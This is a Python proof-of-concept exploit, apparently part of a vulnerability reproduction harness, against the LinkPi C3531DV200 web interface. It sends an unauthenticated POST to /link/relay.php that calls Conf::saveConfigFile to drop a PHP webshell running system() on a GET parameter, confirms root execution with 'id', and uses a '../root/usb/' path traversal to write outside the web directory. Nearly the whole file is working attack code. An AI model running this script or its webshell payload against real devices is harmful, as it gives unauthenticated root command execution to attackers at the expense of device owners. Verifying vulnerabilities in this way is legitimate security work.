#!/usr/bin/env python3
"""VULN-relay-saveconfigfile-filewrite-rce - LinkPi C3531DV200 web UI unauthenticated
arbitrary file write -> root webshell via POST /link/relay.php ->
Link\\Ctx\\Conf::saveConfigFile.

/link/webflex/link/relay.php takes a JSON body {"url": "<Class>/<func>",
"data": ...} and invokes any method of any Link\\Ctx\\* class through
ReflectionClass::invokeArgs($obj, [$data]) without including link/session.php
(the same unauthenticated dispatcher behind CVE-2026-155911).  Because the
body is json_decode()d with associative=true, `data` can be a JSON object, so
array-parameter methods are reachable too.

Sink (Link\\Ctx\\Conf::saveConfigFile, link/ctx/conf.php):
    file_put_contents("/link/" . $param["path"], $param['data']);
No allow-list, no `..` filter.  nginx serves the webroot /link/webflex and
passes every *.php to php-fpm running as root, so writing
webflex/<name>.php drops an unauthenticated root webshell.  The path is
concatenated onto "/link/", so "../root/usb/x" also escapes /link/ and lands
in /root/usb/x, which nginx exposes unauthenticated under the /usb/ alias
(arbitrary absolute path write).

Steps (all through the nginx front-end; every request carries X-Repro-Nonce):
  1. control: GET /dashboard.php          -> 302 /login.php (session gate)
  2. control: GET /<name>.php             -> 404 before the write
  3. control: GET /usb/<trav>             -> 404 before the write
  4. trigger: POST /link/relay.php {"url":"conf/saveConfigFile",
              "data":{"path":"webflex/<name>.php","data":"<?php ... ?>"}}
  5. readback: GET /<name>.php?c=id       -> run marker (contains the nonce)
              + uid=0(root) + REMOTE_ADDR of the client (non-loopback)
  6. traversal: POST the same method with path "../root/usb/<trav>" and read
     it back through /usb/<trav>         -> write escapes /link/

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.request
import uuid


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    """Return (status, headers_dict, body_text). Never raises; no proxy; carries nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay_save(base, path, content):
    payload = json.dumps({"url": "conf/saveConfigFile",
                          "data": {"path": path, "data": content}})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    ns = re.sub(r"[^A-Za-z0-9_-]", "", nonce()) or "NOENV"
    rand = uuid.uuid4().hex[:8]
    php_name = "fwprobe_%s.php" % rand
    trav_name = "fwprobe_trav_%s.txt" % rand
    marker = "FWPROBE_%s_%s" % (ns, rand)

    php_code = ('<?php echo "%s|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; '
                'system($_GET["c"] ?? "id"); ?>' % marker)

    # 1. control: the normal UI page is gated by link/session.php
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to login (auth gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2./3. controls: target files do not exist before the trigger
    st_p, _, _ = http_request(base + "/" + php_name)
    st_t, _, _ = http_request(base + "/usb/" + trav_name)
    checks.add("control: GET /%s and /usb/%s are 404 before trigger" % (php_name, trav_name),
               st_p == 404 and st_t == 404,
               "HTTP php=%s usb=%s" % (st_p, st_t))

    # 4. trigger: unauthenticated POST /link/relay.php -> Conf::saveConfigFile
    st, hdrs, body = relay_save(base, "webflex/" + php_name, php_code)
    result_field = None
    try:
        result_field = json.loads(body).get("result")
    except Exception:
        pass
    checks.add("trigger: POST /link/relay.php conf/saveConfigFile accepted without session",
               st == 200 and result_field == "OK",
               "HTTP %s result=%r body[:120]=%r" % (st, result_field, body[:120]))

    # 5. readback: fetch the written PHP shell and execute `id`
    st, hdrs, body = http_request(base + "/" + php_name + "?c=id")
    m_id = re.search(r"uid=0\(root\)\s+gid=0\(root\)", body)
    m_rem = re.search(r"REMOTE=([0-9A-Fa-f:.]+)", body)
    remote_ip = m_rem.group(1) if m_rem else ""
    checks.add("readback: GET /%s?c=id runs as root and echoes run marker" % php_name,
               st == 200 and marker in body and bool(m_id),
               "HTTP %s body=%r" % (st, body.strip()[:160]))
    if m_id and marker in body:
        evidence_parts.append("GET /%s?c=id -> %r" % (php_name, body.strip()[:100]))

    # 6. source: the webshell sees a non-loopback client address
    non_loop = bool(remote_ip) and remote_ip not in ("127.0.0.1", "::1", "0.0.0.0")
    checks.add("source: request reaches PHP from a non-loopback client",
               non_loop, "REMOTE_ADDR=%r" % remote_ip)
    if non_loop:
        evidence_parts.append("client %s" % remote_ip)

    # 7. traversal: the same method writes outside /link/ (../root/usb)
    st, hdrs, body = relay_save(base, "../root/usb/" + trav_name, marker)
    ok_trig = st == 200 and '"OK"' in body
    st2, _, body2 = http_request(base + "/usb/" + trav_name)
    checks.add("traversal: path ../root/usb/%s escapes /link/ and is served via /usb/" % trav_name,
               ok_trig and st2 == 200 and marker in body2,
               "trigger HTTP %s readback HTTP %s body=%r" % (st, st2, body2.strip()[:80]))
    if ok_trig and st2 == 200 and marker in body2:
        evidence_parts.append("traversal /usb/%s -> %r" % (trav_name, body2.strip()[:40]))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "arbitrary file write -> root webshell via /link/relay.php")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
